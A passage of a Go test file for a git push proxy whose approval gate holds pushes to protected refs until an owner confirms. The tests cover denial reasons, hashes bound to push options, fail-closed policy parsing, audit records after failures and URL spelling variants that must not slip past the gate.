		{"denied by owner", &fakeConf{consume: &confirmation.ConsumeResult{Reason: "denied_by_owner: not\ntoday"}}, "c-1",
			gateDenied, "denied_by_owner", http.StatusForbidden, "The owner denied it: not today"},
		{"denied without reason", &fakeConf{consume: &confirmation.ConsumeResult{}}, "c-1",
			gateDenied, "denied_by_owner", http.StatusForbidden, "The owner denied it."},
		{"expired", &fakeConf{consume: &confirmation.ConsumeResult{Reason: "approval_expired"}}, "c-1",
			gateDenied, "approval_expired", http.StatusForbidden, "expired"},
		{"confirmation expired", &fakeConf{consume: &confirmation.ConsumeResult{Reason: "confirmation_expired"}}, "c-1",
			gateDenied, "confirmation_expired", http.StatusForbidden, "expired"},
		{"replayed", &fakeConf{consume: &confirmation.ConsumeResult{Reason: "denied_replayed"}}, "c-1",
			gateDenied, "denied_replayed", http.StatusForbidden, "already used"},
		{"hash mismatch", &fakeConf{consume: &confirmation.ConsumeResult{Reason: "args_hash_mismatch"}}, "c-1",
			gateDenied, "args_hash_mismatch", http.StatusForbidden, "differs from the approved one"},
		{"still pending", &fakeConf{consume: &confirmation.ConsumeResult{Reason: "confirmation_pending"}}, "c-1",
			gateDenied, "confirmation_pending", http.StatusForbidden, "not decided yet"},
		{"grant revoked", &fakeConf{consume: &confirmation.ConsumeResult{Reason: "grant_revoked"}}, "c-1",
			gateDenied, "grant_revoked", http.StatusForbidden, "no longer holds"},
		{"standing not live", &fakeConf{consume: &confirmation.ConsumeResult{Reason: "standing_grant_not_live"}}, "c-1",
			gateDenied, "standing_grant_not_live", http.StatusForbidden, "no longer live"},
		{"unknown reason", &fakeConf{consume: &confirmation.ConsumeResult{Reason: "no_owner"}}, "c-1",
			gateDenied, "no_owner", http.StatusForbidden, "Reason: no_owner"},
	}
	for _, tc := range cases {
		for _, sideband := range []bool{true, false} {
			t.Run(fmt.Sprintf("%s/sideband=%v", tc.name, sideband), func(t *testing.T) {
				conf := &fakeConf{check: tc.conf.check, checkErr: tc.conf.checkErr,
					consume: tc.conf.consume, consumeErr: tc.conf.consumeErr}
				h := newGateHarness(t, conf)
				caps := "report-status"
				if sideband {
					caps += " side-band-64k"
				}
				rec, res, err := h.push(t, h.grant(gatedCeiling), tc.confID, mainPush(caps))
				require.NoError(t, err)
				require.Equal(t, http.StatusOK, rec.Code)
				require.Equal(t, "application/x-git-receive-pack-result", rec.Header().Get("Content-Type"))
				require.Zero(t, h.creds.calls.Load(), "no credential resolve while refused")
				require.Zero(t, h.hits.Load(), "no upstream connection while refused")

				ng := "ng refs/heads/main skquad: " + tc.wantCode + "\n"
				wantReport := pkt("unpack ng\n") + pkt(ng) + "0000"
				if sideband {
					remote, report := demux(t, rec.Body.String())
					require.Equal(t, wantReport, report)
					require.Contains(t, strings.Join(remote, "\n"), tc.wantHint)
				} else {
					require.Equal(t, wantReport, rec.Body.String())
				}

				require.Equal(t, tc.wantGate, res.Gate)
				require.Equal(t, tc.wantStatus, res.StatusCode)
				require.NotEmpty(t, res.Refused)
				require.Equal(t, []string{"refs/heads/main"}, res.MatchedPatterns)
				require.Equal(t, []string{"refs/heads/main"}, res.RefsRequested)
				require.Len(t, res.Commands, 1)
				if tc.confID != "" {
					require.Zero(t, conf.checks.Load(), "a retry never opens a new request")
					require.Equal(t, tc.confID, conf.lastConsumeID)
				} else {
					require.Zero(t, conf.consumes.Load())
				}
			})
		}
	}
}

func TestGateWithoutConfirmationClientRefuses(t *testing.T) {
	h := newGateHarness(t, nil)
	rec, res, err := h.push(t, h.grant(gatedCeiling), "", mainPush("report-status"))
	require.NoError(t, err)
	require.Equal(t, gateUnavailable, res.Gate)
	require.Equal(t, "confirmation_unavailable", res.Refused)
	require.Contains(t, rec.Body.String(), "skquad: confirmation_unavailable")
	require.Zero(t, h.creds.calls.Load())
	require.Zero(t, h.hits.Load())
}

func TestGateCheckSendsIdentityHashAndDisplay(t *testing.T) {
	conf := &fakeConf{check: &confirmation.CheckResult{Mode: "pending", ConfirmationID: "c-9"}}
	h := newGateHarness(t, conf)
	body := pushBody(
		pushCmd(sha40b, sha40c, "refs/heads/main", "report-status"),
		pushCmd(zero40, sha40, "refs/heads/agent/x", ""),
	)
	_, res, err := h.push(t, h.grant(gatedCeiling), "", body)
	require.NoError(t, err)
	require.Equal(t, "c-9", res.ConfirmationID)
	require.Equal(t, "git_push#acme/api#refs/heads/main", conf.lastTool)
	want, err := pushArgsHash("git-hub-1", "agent-1", "acme/api", []pushCommand{
		{Ref: "refs/heads/main", Old: sha40b, New: sha40c},
		{Ref: "refs/heads/agent/x", Old: zero40, New: sha40},
	}, nil)
	require.NoError(t, err)
	require.Equal(t, want, conf.lastHash)
	require.Equal(t, `acme/api via "git-hub-1":`+"\nmatched refs/heads/main: 1 update\nupdate refs/heads/main 3f2a9c1..8b07d44"+
		"\n+1 other refs in this push (not gated)", conf.lastDisplay)
}

func TestGateReleasesApprovedPush(t *testing.T) {
	cases := []struct {
		name     string
		conf     *fakeConf
		confID   string
		wantGate string
		standing string
	}{
		{"approved once", &fakeConf{consume: &confirmation.ConsumeResult{Allowed: true, Mode: "once"}}, "c-1", gateApprovedOnce, ""},
		{"standing on retry", &fakeConf{consume: &confirmation.ConsumeResult{Allowed: true, Mode: "standing", MatchedStandingGrantID: "sg-1"}}, "c-1", gateStanding, "sg-1"},
		{"standing on check", &fakeConf{check: &confirmation.CheckResult{Mode: "auto", MatchedStandingGrantID: "sg-2"}}, "", gateStanding, "sg-2"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			h := newGateHarness(t, tc.conf)
			rec, res, err := h.push(t, h.grant(gatedCeiling), tc.confID, mainPush("report-status"))
			require.NoError(t, err)
			require.Equal(t, http.StatusOK, rec.Code)
			require.Equal(t, int64(1), h.hits.Load())
			require.Equal(t, int64(1), h.creds.calls.Load())
			require.Empty(t, res.Refused)
			require.Equal(t, tc.wantGate, res.Gate)
			require.Equal(t, tc.standing, res.StandingGrantID)
			require.Equal(t, []string{"refs/heads/main"}, res.RefsAdvanced)
		})
	}
}

func TestGateAllowListFirst(t *testing.T) {
	// A ref push_refs_allow denies is denied outright, never sent for
	// approval.
	conf := &fakeConf{check: &confirmation.CheckResult{Mode: "pending", ConfirmationID: "c-1"}}
	h := newGateHarness(t, conf)
	g := h.grant(`{"repos_allow":["acme/*"],"allow_push":true,"push_refs_allow":["refs/heads/agent/*"],"push_refs_confirm":["refs/heads/main"]}`)
	_, _, err := h.push(t, g, "", mainPush("report-status"))
	require.ErrorIs(t, err, drivers.ErrDenied)
	require.Contains(t, err.Error(), "push_ref_denied")
	require.Zero(t, conf.checks.Load())
}

func TestGateUngatedRefsAndFetchesPass(t *testing.T) {
	conf := &fakeConf{check: &confirmation.CheckResult{Mode: "pending", ConfirmationID: "c-1"}}
	h := newGateHarness(t, conf)
	g := h.grant(gatedCeiling)
	_, res, err := h.push(t, g, "", pushBody(pushCmd(zero40, sha40, "refs/heads/agent/x", "report-status")))
	require.NoError(t, err)
	require.Equal(t, gateNone, res.Gate)
	require.Empty(t, res.Refused)
	require.Equal(t, []drivers.PushCommand{{Ref: "refs/heads/agent/x", Old: zero40, New: sha40, Kind: "create"}}, res.Commands)

	// The flush-only probe has no commands and passes.
	_, res, err = h.push(t, g, "", "0000")
	require.NoError(t, err)
	require.Equal(t, gateNone, res.Gate)

	// The receive-pack advertisement is never gated.
	req := streamReq("agent-1", g, "acme/api.git/info/refs")
	_, res, err = serve(t, h.d, req, http.MethodGet, "http://g/x?service=git-receive-pack")
	require.NoError(t, err)
	require.Empty(t, res.Gate)
	require.Zero(t, conf.checks.Load())
}

func TestGateSecondResourceForSameRepoIsGated(t *testing.T) {
	// The push goes through an ungated resource; another grant for the
	// same upstream repo (base_url spelled differently) carries the gate.
	conf := &fakeConf{check: &confirmation.CheckResult{Mode: "pending", ConfirmationID: "c-1"}}
	h := newGateHarness(t, conf)
	cur := h.grant(`{"repos_allow":["acme/*"],"allow_push":true}`)
	other := gitGrant("git-hub-2", strings.ToUpper(h.up.URL[:7])+h.up.URL[7:]+"/",
		`{"repos_allow":["acme/api.git"],"push_refs_confirm":["refs/heads/main"]}`, `{}`)
	req := streamReq("agent-1", cur, "acme/api.git/git-receive-pack")
	req.Agent.Snapshot = &policy.Snapshot{AgentID: "agent-1", Grants: []policy.Grant{*cur, other}}
	req.Payload = []byte(mainPush("report-status"))
	_, res, err := serve(t, h.d, req, http.MethodPost, "http://g/x")
	require.NoError(t, err)
	require.Equal(t, gatePending, res.Gate)
	require.Zero(t, h.hits.Load())
	require.Zero(t, h.creds.calls.Load())
	require.Equal(t, int64(1), conf.checks.Load())
}

func TestNoConfirmKeyIsUnchanged(t *testing.T) {
	// A resource without push_refs_confirm behaves exactly as before:
	// no confirmation call, no gate fields, the upstream answer verbatim.
	for _, conf := range []*fakeConf{nil, {}} {
		h := newGateHarness(t, conf)
		body := mainPush("report-status side-band-64k")
		rec, res, err := h.push(t, h.grant(`{"repos_allow":["acme/*"],"allow_push":true}`), "ignored-id", body)
		require.NoError(t, err)
		require.Equal(t, pkt("unpack ok\n")+pkt("ok refs/heads/main\n")+"0000", rec.Body.String())
		require.Equal(t, &drivers.StreamResult{
			Repo: "acme/api", Service: ServiceReceivePack, StatusCode: http.StatusOK,
			RefsRequested: []string{"refs/heads/main"}, RefsAdvanced: []string{"refs/heads/main"},
		}, res)
		if conf != nil {
			require.Zero(t, conf.checks.Load())
			require.Zero(t, conf.consumes.Load())
		}
	}
}

// ── renderer ─────────────────────────────────────────────────────────────

func TestReceivePackRefusalFraming(t *testing.T) {
	remote := []string{"line one", "line\ntwo"}
	// No side-band: bare report-status.
	bare := string(receivePackRefusal([]string{"refs/heads/main", "refs/tags/v1"}, "report-status", remote, "skquad: x"))
	require.Equal(t, pkt("unpack ng\n")+pkt("ng refs/heads/main skquad: x\n")+pkt("ng refs/tags/v1 skquad: x\n")+"0000", bare)

	// side-band-64k: remote lines on band 2, report on band 1, closing flush.
	got, report := demux(t, string(receivePackRefusal([]string{"refs/heads/main"}, "report-status-v2 side-band-64k", remote, "skquad: x")))
	require.Equal(t, []string{"line one", "line two"}, got)
	require.Equal(t, pkt("unpack ng\n")+pkt("ng refs/heads/main skquad: x\n")+"0000", report)

	// Old side-band: band packets stay within 1000 bytes.
	var refs []string
	for i := 0; i < 60; i++ {
		refs = append(refs, fmt.Sprintf("refs/heads/branch-%03d", i))
	}
	out := string(receivePackRefusal(refs, "report-status side-band", nil, "skquad: x"))
	_, report = demux(t, out)
	require.True(t, strings.HasPrefix(report, pkt("unpack ng\n")))
	for rest := out; rest != "0000"; {
		n, err := strconv.ParseUint(rest[:4], 16, 32)
		require.NoError(t, err)
		require.LessOrEqual(t, n, uint64(1000))
		rest = rest[n:]
	}
}

func TestReceivePackRefusalWithoutReportStatus(t *testing.T) {
	rec := httptest.NewRecorder()
	writeReceivePackRefusal(rec, []string{"refs/heads/main"}, "", []string{"needs approval"}, "skquad: approval_pending c-1")
	require.Equal(t, http.StatusForbidden, rec.Code)
	require.Contains(t, rec.Body.String(), "needs approval")
	require.Contains(t, rec.Body.String(), "skquad: approval_pending c-1")
}

func TestStaleRendererWrapsSideband(t *testing.T) {
	cmd := pkt(sha40b + " " + sha40c + " refs/heads/main\x00report-status side-band-64k\n")
	r := httptest.NewRequest(http.MethodPost, "/git/dead/acme/api.git/git-receive-pack", bytes.NewReader([]byte(cmd+"0000PACK")))
	w := httptest.NewRecorder()
	RenderStaleError(w, r, StaleCandidate{ResourceID: "live"}, "acme/api", ServiceReceivePack, false)
	remote, report := demux(t, w.Body.String())
	require.Len(t, remote, 1)
	require.Contains(t, remote[0], "git_remote_stale")
	require.True(t, strings.HasPrefix(report, pkt("unpack ng\n")), "unpack pkt length must be right: %q", report)
	require.Contains(t, report, "ng refs/heads/main skquad: git_remote_stale")
}

// ── failures after the gate (the approval is spent) ──────────────────────

func TestGateKeepsAuditAndAnswersInBandWhenAnApprovedPushFails(t *testing.T) {
	conf := &fakeConf{consume: &confirmation.ConsumeResult{Allowed: true, Mode: "once"}}
	h := newGateHarness(t, conf)
	g := h.grant(`{"repos_allow":["acme/*"],"allow_push":true,"rate_per_min":1,"push_refs_confirm":["refs/heads/main"]}`)

	_, res, err := h.push(t, g, "c-1", mainPush("report-status side-band-64k"))
	require.NoError(t, err)
	require.Equal(t, gateApprovedOnce, res.Gate)

	// The second approved push is consumed, then rate limited.
	rec, res, err := h.push(t, g, "c-2", mainPush("report-status side-band-64k"))
	require.ErrorIs(t, err, drivers.ErrDenied)
	require.Contains(t, err.Error(), "rate_limited")
	require.Equal(t, int64(2), conf.consumes.Load())
	require.Equal(t, int64(1), h.hits.Load(), "nothing more reached upstream")
	require.NotNil(t, res, "the audit keeps the gate")
	require.Equal(t, gateApprovedOnce, res.Gate)
	require.Equal(t, "c-2", res.ConfirmationID)
	require.Equal(t, ServiceReceivePack, res.Service)
	require.Equal(t, "acme/api", res.Repo)
	require.Equal(t, []string{"refs/heads/main"}, res.MatchedPatterns)
	require.Equal(t, []string{"refs/heads/main"}, res.RefsRequested)
	require.Len(t, res.Commands, 1)
	// Answered in-band: git prints why and that a new approval is needed.
	require.Equal(t, http.StatusOK, rec.Code)
	remote, report := demux(t, rec.Body.String())
	require.Equal(t, pkt("unpack ng\n")+pkt("ng refs/heads/main skquad: rate_limited after approval c-2\n")+"0000", report)
	joined := strings.Join(remote, "\n")
	require.Contains(t, joined, "approval c-2 for acme/api was used, but the push failed (rate_limited)")
	require.Contains(t, joined, "Nothing was pushed.")
	require.Contains(t, joined, "push again without the header")
}

func TestGateKeepsAuditWhenCredentialsFailAfterApproval(t *testing.T) {
	conf := &fakeConf{consume: &confirmation.ConsumeResult{Allowed: true, Mode: "standing", MatchedStandingGrantID: "sg-1"}}
	h := newGateHarness(t, conf)
	h.creds.err = errors.New("vault down")
	rec, res, err := h.push(t, h.grant(gatedCeiling), "c-1", mainPush("report-status"))
	require.ErrorIs(t, err, drivers.ErrDenied)
	require.Contains(t, err.Error(), "credentials_unavailable")
	require.Equal(t, gateStanding, res.Gate)
	require.Equal(t, "c-1", res.ConfirmationID)
	require.Equal(t, "sg-1", res.StandingGrantID)
	require.Equal(t, pkt("unpack ng\n")+pkt("ng refs/heads/main skquad: credentials_unavailable after approval c-1\n")+"0000",
		rec.Body.String())
	require.Zero(t, h.hits.Load())
}

func TestGateKeepsAuditWithoutSpentApproval(t *testing.T) {
	// No approval was spent (the ref is not gated, or a standing grant
	// matched on check): the error path is as before, nothing is
	// written, but the audit still carries the gate fields.
	for _, tc := range []struct {
		name, body string
		conf       *fakeConf
		wantGate   string
	}{
		{"standing on check", mainPush("report-status"),
			&fakeConf{check: &confirmation.CheckResult{Mode: "auto", MatchedStandingGrantID: "sg-1"}}, gateStanding},
	} {
		t.Run(tc.name, func(t *testing.T) {
			h := newGateHarness(t, tc.conf)
			h.creds.err = errors.New("vault down")
			rec, res, err := h.push(t, h.grant(gatedCeiling), "", tc.body)
			require.ErrorIs(t, err, drivers.ErrDenied)
			require.NotNil(t, res)
			require.Equal(t, tc.wantGate, res.Gate)
			require.Equal(t, ServiceReceivePack, res.Service)
			require.Len(t, res.Commands, 1)
			require.Zero(t, rec.Body.Len(), "nothing written: the route answers")
		})
	}

	// S-425: an unmatched ref in a gated repo needs the alias lookup,
	// which needs the credential. With the credential down the lookup
	// fails closed: the push is refused in-band as transient and nothing
	// goes upstream.
	h := newGateHarness(t, &fakeConf{})
	h.creds.err = errors.New("vault down")
	_, res, err := h.push(t, h.grant(gatedCeiling), "", pushBody(pushCmd(zero40, sha40, "refs/heads/agent/x", "report-status")))
	require.NoError(t, err)
	require.NotNil(t, res)
	require.Equal(t, "alias_check_unavailable", res.Refused)
	require.Zero(t, h.hits.Load())
	require.Zero(t, h.lsRefs.Load(), "no credential, no lookup request")

	// No push_refs_confirm in scope: exactly as before (no result).
	h = newGateHarness(t, &fakeConf{})
	h.creds.err = errors.New("vault down")
	_, res, err = h.push(t, h.grant(`{"repos_allow":["acme/*"],"allow_push":true}`), "", mainPush("report-status"))
	require.ErrorIs(t, err, drivers.ErrDenied)
	require.Nil(t, res)
}

// ── a large held push is drained whole ──────────────────────────────────

// countingReader counts the bytes read through it.
type countingReader struct {
	r io.Reader
	n atomic.Int64
}

func (c *countingReader) Read(p []byte) (int, error) {
	n, err := c.r.Read(p)
	c.n.Add(int64(n))
	return n, err
}

func TestRefusedPushBodyIsDrainedPastSixteenMiB(t *testing.T) {
	// A held push larger than the old 16 MiB drain cap used to be cut
	// off mid-upload; curl then re-sent a truncated body and git
	// printed "Everything up-to-date". The whole body must be read.
	conf := &fakeConf{check: &confirmation.CheckResult{Mode: "pending", ConfirmationID: "c-1"}}
	h := newGateHarness(t, conf)
	const packSize = 24 << 20
	head := mainPush("report-status side-band-64k")
	body := &countingReader{r: io.MultiReader(strings.NewReader(head), io.LimitReader(zeroReader{}, packSize))}
	req := streamReq("agent-1", h.grant(gatedCeiling), "acme/api.git/git-receive-pack")
	rec := &flushCountingRecorder{ResponseRecorder: httptest.NewRecorder()}
	r := httptest.NewRequest(http.MethodPost, "http://g/x", body)
	res, err := h.d.ServeStream(rec, r, req)
	require.NoError(t, err)
	require.Equal(t, gatePending, res.Gate)
	require.Equal(t, int64(len(head)+packSize), body.n.Load(), "the whole body was drained")
	_, report := demux(t, rec.Body.String())
	require.Contains(t, report, "approval_pending c-1")
}

type zeroReader struct{}

func (zeroReader) Read(p []byte) (int, error) {
	clear(p)
	return len(p), nil
}

// ── scope spellings end to end ──────────────────────────────────────────

func TestGateSecondResourceSpelledWithZeroPortOrDotSegments(t *testing.T) {
	// The push goes through an ungated resource whose base_url reaches
	// the gated resource's upstream under another spelling.
	for _, spell := range []func(up string) string{
		func(up string) string { // leading-zero port: the same socket
			u := strings.TrimPrefix(up, "http://")
			i := strings.LastIndexByte(u, ':')
			return "http://" + u[:i+1] + "0" + u[i+1:]
		},
		func(up string) string { return up + "/x/.." },
		func(up string) string { return up + "/." },
	} {
		conf := &fakeConf{check: &confirmation.CheckResult{Mode: "pending", ConfirmationID: "c-1"}}
		h := newGateHarness(t, conf)
		base := spell(h.up.URL)
		t.Run(base, func(t *testing.T) {
			cur := grantFor(fmt.Sprintf(`{"base_url":%q}`, base), `{"repos_allow":["acme/*"],"allow_push":true}`, `{"allow_push":true}`, "internal")
			gated := gitGrant("git-hub-2", h.up.URL, gatedCeiling, `{}`)
			req := streamReq("agent-1", cur, "acme/api.git/git-receive-pack")
			req.Agent.Snapshot = &policy.Snapshot{AgentID: "agent-1", Grants: []policy.Grant{*cur, gated}}
			req.Payload = []byte(mainPush("report-status"))
			_, res, err := serve(t, h.d, req, http.MethodPost, "http://g/x")
			require.NoError(t, err)
			require.Equal(t, gatePending, res.Gate)
			require.Equal(t, int64(1), conf.checks.Load())
			require.Zero(t, h.hits.Load())
			require.Empty(t, res.RefsAdvanced)
		})
	}
}

// ── push options ─────────────────────────────────────────────────────────

func TestGateBindsPushOptions(t *testing.T) {
	conf := &fakeConf{check: &confirmation.CheckResult{Mode: "pending", ConfirmationID: "c-1"}}
	h := newGateHarness(t, conf)
	body := pushBodyWithOptions([]string{"ci.variable=DEPLOY=1"},
		pushCmd(sha40b, sha40c, "refs/heads/main", "report-status side-band-64k push-options"))
	rec, res, err := h.push(t, h.grant(gatedCeiling), "", body)
	require.NoError(t, err)
	require.Equal(t, gatePending, res.Gate)
	want, err := pushArgsHash("git-hub-1", "agent-1", "acme/api",
		[]pushCommand{{Ref: "refs/heads/main", Old: sha40b, New: sha40c}}, []string{"ci.variable=DEPLOY=1"})
	require.NoError(t, err)
	require.Equal(t, want, conf.lastHash)
	require.Contains(t, conf.lastDisplay, `push option: "ci.variable=DEPLOY=1"`)
	remote, _ := demux(t, rec.Body.String())
	require.Contains(t, strings.Join(remote, "\n"), "push origin -o ci.variable=DEPLOY=1 +"+sha40c+":refs/heads/main")

	// The retry is consumed against the hash with the options, so an
	// approval for the push without them does not match one with them.
	conf.consume = &confirmation.ConsumeResult{Allowed: true, Mode: "once"}
	_, _, err = h.push(t, h.grant(gatedCeiling), "c-1", mainPush("report-status push-options"))
	require.Error(t, err, "push-options announced but no option section: malformed")
	_, res, err = h.push(t, h.grant(gatedCeiling), "c-1", pushBodyWithOptions(nil,
		pushCmd(sha40b, sha40c, "refs/heads/main", "report-status push-options")))
	require.NoError(t, err)
	require.NotEqual(t, want, conf.lastHash)
	require.Equal(t, gateApprovedOnce, res.Gate)
}

func TestGateBindsPushOptionsAnnouncedOnALaterCommand(t *testing.T) {
	// receive-pack reads a feature list on every command line: options
	// announced on the second command reach the forge, so they must be
	// in the hash and on the owner's card too.
	conf := &fakeConf{check: &confirmation.CheckResult{Mode: "pending", ConfirmationID: "c-1"}}
	h := newGateHarness(t, conf)
	cmds := []string{
		pushCmd(zero40, sha40, "refs/heads/agent/x", "report-status"),
		pushCmd(sha40b, sha40c, "refs/heads/main", "push-options"),
	}
	_, res, err := h.push(t, h.grant(gatedCeiling), "", pushBodyWithOptions([]string{"merge_request.create"}, cmds...))
	require.NoError(t, err)
	require.Equal(t, gatePending, res.Gate)
	parsed := []pushCommand{
		{Ref: "refs/heads/agent/x", Old: zero40, New: sha40},
		{Ref: "refs/heads/main", Old: sha40b, New: sha40c},
	}
	want, err := pushArgsHash("git-hub-1", "agent-1", "acme/api", parsed, []string{"merge_request.create"})
	require.NoError(t, err)
	require.Equal(t, want, conf.lastHash)
	require.Contains(t, conf.lastDisplay, `push option: "merge_request.create"`)
	require.Zero(t, h.hits.Load())
}

func TestGateRefusesOptionsItCannotShow(t *testing.T) {
	conf := &fakeConf{check: &confirmation.CheckResult{Mode: "pending", ConfirmationID: "c-1"}}
	h := newGateHarness(t, conf)
	body := pushBodyWithOptions([]string{"ci.variable=NOTE=" + strings.Repeat("x", 990), "merge_request.merge_when_pipeline_succeeds"},
		pushCmd(sha40b, sha40c, "refs/heads/main", "report-status push-options"))
	_, _, err := h.push(t, h.grant(gatedCeiling), "", body)
	require.Error(t, err)
	var denied *drivers.DeniedError
	require.ErrorAs(t, err, &denied)
	require.Equal(t, "push_options_undisplayable", denied.Reason)
	require.Zero(t, conf.checks.Load(), "no approval is asked for")
	require.Zero(t, h.hits.Load())
}

func TestUngatedPushForwardsOptionsUnread(t *testing.T) {
	// Without push_refs_confirm in scope (and on a gated resource, for a
	// push touching no gated ref) the option section is not read: an
	// empty option, more than pushGateMaxOptions options and options
	// over the capture bound all forward byte-identical, as before.
	var many, big []string
	for i := 0; i < 300; i++ {
		many = append(many, fmt.Sprintf("k%d=v", i))
	}
	for i := 0; i < 40; i++ {
		big = append(big, strings.Repeat("o", 30000))
	}
	const ungated = `{"repos_allow":["acme/*"],"allow_push":true}`
	for name, opts := range map[string][]string{"empty": {""}, "300 options": many, "over 1 MiB": big} {
		for _, tc := range []struct{ ceiling, ref string }{
			{ungated, "refs/heads/main"},
			{gatedCeiling, "refs/heads/agent/x"},
		} {
			t.Run(name+" "+tc.ref, func(t *testing.T) {
				h := newGateHarness(t, &fakeConf{})
				var opt strings.Builder
				for _, o := range opts {
					opt.WriteString(pkt(o + "\n"))
				}
				if len(opts) == 1 && opts[0] == "" {
					opt.Reset()
					opt.WriteString("0004")
				}
				body := pushCmd(sha40b, sha40c, tc.ref, "report-status push-options") + "0000" + opt.String() + "0000PACKdata"
				_, _, err := h.push(t, h.grant(tc.ceiling), "", body)
				require.NoError(t, err)
				require.Equal(t, int64(1), h.hits.Load())
				require.Equal(t, body, *h.body.Load())
			})
		}
	}
}

// ── scope: git_gated_repos from the snapshot (ADR-0025 D2) ──────────────

func TestScopedConfirmGitGatedRepos(t *testing.T) {
	// The agent holds only res-b (ungated); the snapshot lists the gate
	// of res-a, a resource the agent is not granted.
	const ungated = `{"repos_allow":["acme/*"],"allow_push":true}`
	entry := func(baseURL, repos, confirm string) string {
		return fmt.Sprintf(`{"base_url":%q,"repos":%s,"push_refs_confirm":%s}`, baseURL, repos, confirm)
	}
	main := `["refs/heads/main"]`
	cases := []struct {
		name    string
		curBase string
		gated   string // raw git_gated_repos; "" = absent
		repo    string
		want    []string
	}{
		{"absent", "https://github.com", "", "acme/api", nil},
		{"null", "https://github.com", `null`, "acme/api", nil},
		{"empty list", "https://github.com", `[]`, "acme/api", nil},
		{"same spelling", "https://github.com", `[` + entry("https://github.com", `["acme/api"]`, main) + `]`, "acme/api", []string{"refs/heads/main"}},
		{"repo with .git", "https://github.com", `[` + entry("https://github.com", `["acme/api.git"]`, main) + `]`, "acme/api", []string{"refs/heads/main"}},
		{"pushed repo with .git", "https://github.com", `[` + entry("https://github.com", `["acme/api"]`, main) + `]`, "acme/api.git", []string{"refs/heads/main"}},
		{"repo case", "https://github.com", `[` + entry("https://github.com", `["ACME/Api"]`, main) + `]`, "acme/API", []string{"refs/heads/main"}},
		{"host case and trailing slash", "https://github.com", `[` + entry("https://GitHub.COM/", `["acme/api"]`, main) + `]`, "acme/api", []string{"refs/heads/main"}},
		{"default port", "https://github.com:443", `[` + entry("https://github.com", `["acme/api"]`, main) + `]`, "acme/api", []string{"refs/heads/main"}},
		{"leading-zero port", "https://github.com", `[` + entry("https://github.com:0443/", `["acme/api"]`, main) + `]`, "acme/api", []string{"refs/heads/main"}},
		{"base path with .git and dot segments", "https://git.example.com/scm", `[` + entry("https://git.example.com/x/../scm.git/", `["acme/api"]`, main) + `]`, "acme/api", []string{"refs/heads/main"}},
		{"base path prefix", "https://github.com", `[` + entry("https://github.com/acme", `["api"]`, `["refs/tags/**"]`) + `]`, "acme/api", []string{"refs/tags/**"}},
		{"repo glob", "https://github.com", `[` + entry("https://github.com", `["acme/*"]`, main) + `]`, "acme/api", []string{"refs/heads/main"}},
		{"several entries union", "https://github.com", `[` + entry("https://github.com", `["acme/api"]`, main) + `,` +
			entry("https://github.com/", `["acme/*"]`, `["refs/tags/**","refs/heads/main"]`) + `]`, "acme/api", []string{"refs/heads/main", "refs/tags/**"}},
		{"unknown entry fields ignored", "https://github.com", `[{"resource_id":"res-a","base_url":"https://github.com","repos":["acme/api"],"push_refs_confirm":["refs/heads/main"]}]`,
			"acme/api", []string{"refs/heads/main"}},
		{"other host", "https://github.com", `[` + entry("https://gitlab.com", `["acme/api"]`, main) + `]`, "acme/api", nil},
		{"other port", "https://github.com", `[` + entry("https://github.com:8443", `["acme/api"]`, main) + `]`, "acme/api", nil},
		{"other repo", "https://github.com", `[` + entry("https://github.com", `["acme/web"]`, main) + `]`, "acme/api", nil},
		{"base path not a prefix", "https://github.com", `[` + entry("https://github.com/other", `["acme/api"]`, main) + `]`, "acme/api", nil},
		{"no patterns", "https://github.com", `[` + entry("https://github.com", `["acme/api"]`, `[]`) + `]`, "acme/api", nil},
		{"empty repos list", "https://github.com", `[` + entry("https://github.com", `[]`, main) + `]`, "acme/api", nil},

		// Fail closed.
		{"unparseable pattern list", "https://github.com", `[` + entry("https://github.com", `["acme/api"]`, `"refs/heads/main"`) + `]`, "acme/api",
			[]string{unparseableConfirm}},
		{"invalid pattern kept (matches every ref)", "https://github.com", `[` + entry("https://github.com", `["acme/api"]`, `["refs/tags/v?.*"]`) + `]`, "acme/api",
			[]string{"refs/tags/v?.*"}},
		{"repos missing on the same host", "https://github.com", `[{"base_url":"https://github.com","push_refs_confirm":["refs/heads/main"]}]`, "acme/api",
			[]string{unparseableConfirm}},
		{"repos not a list", "https://github.com", `[` + entry("https://github.com", `"acme/api"`, main) + `]`, "acme/api", []string{unparseableConfirm}},
		{"empty repo glob", "https://github.com", `[` + entry("https://github.com", `[" "]`, main) + `]`, "acme/api", []string{unparseableConfirm}},
		{"unreadable repos on another host", "https://github.com", `[` + entry("https://gitlab.com", `"oops"`, main) + `]`, "acme/api", nil},
		{"unreadable base_url", "https://github.com", `[` + entry("https://github.com:99999999999999999999", `["acme/api"]`, main) + `]`, "acme/api",
			[]string{unparseableConfirm}},
		{"empty base_url", "https://github.com", `[` + entry("", `["acme/api"]`, main) + `]`, "acme/api", []string{unparseableConfirm}},
		{"unreadable base_url, no patterns", "https://github.com", `[` + entry("::", `["acme/api"]`, `[]`) + `]`, "acme/api", nil},
		{"base_url not a string", "https://github.com", `[{"base_url":1,"repos":["acme/api"],"push_refs_confirm":["refs/heads/main"]}]`, "acme/api",
			[]string{unparseableConfirm}},
		{"entry not an object", "https://github.com", `["https://github.com/acme/api"]`, "acme/api", []string{unparseableConfirm}},
		{"null entry", "https://github.com", `[null]`, "acme/api", []string{unparseableConfirm}},
		{"value not a list", "https://github.com", `{"base_url":"https://github.com"}`, "acme/api", []string{unparseableConfirm}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			cur := gitGrant("res-b", tc.curBase, ungated, `{"allow_push":true}`)
			snap := &policy.Snapshot{AgentID: "agent-1", Grants: []policy.Grant{cur}}
			if tc.gated != "" {
				snap.GitGatedRepos = json.RawMessage(tc.gated)
			}
			pol, err := EffectivePolicy(cur.Config, cur.Ceiling, cur.Constraints)
			require.NoError(t, err)
			got := scopedConfirmPatterns(&snap.Grants[0], pol, snap, tc.repo)
			if tc.want == nil {
				require.Empty(t, got)
				return
			}
			require.Equal(t, tc.want, got)
		})
	}
}

func TestScopedConfirmGitGatedReposAddsToGrants(t *testing.T) {
	// The snapshot list adds to the grant-based union; duplicates fold.
	cur := gitGrant("res-b", "https://github.com", `{"repos_allow":["acme/*"],"allow_push":true,"push_refs_confirm":["refs/heads/main"]}`, `{}`)
	snap := &policy.Snapshot{AgentID: "agent-1", Grants: []policy.Grant{cur},
		GitGatedRepos: json.RawMessage(`[{"base_url":"https://github.com","repos":["acme/api"],"push_refs_confirm":["refs/heads/main","refs/tags/**"]}]`)}
